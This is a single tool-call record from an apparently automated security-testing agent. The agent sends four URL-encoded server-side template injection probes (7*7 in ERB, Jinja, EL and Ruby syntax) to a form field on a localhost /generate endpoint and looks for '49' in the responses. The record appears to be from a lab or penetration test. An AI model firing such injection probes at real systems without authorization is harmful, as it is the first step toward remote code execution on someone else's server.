# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 批量测试4个SSTI探测payload，keyword=49检测求值","directly_call_identifier":"ssti_probe_batch","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":3,"delay-seconds":0,"https":"auto","keyword":"49","max-body-size":4096,"method":"GET","packet":"POST /generate HTTP/1.1\nHost: 127.0.0.1:4567\nContent-Type: application/x-www-form-urlencoded\nUser-Agent: Mozilla/5.0\n\nsentence={{PATH}}\u0026number=1","paths":"%3C%25%3D+7%2A7+%25%3E\n%7B%7B7%2A7%7D%7D\n%24%7B7%2A7%7D\n%23%7B7%2A7%7D","redirect-times":3,"timeout":10}}
```

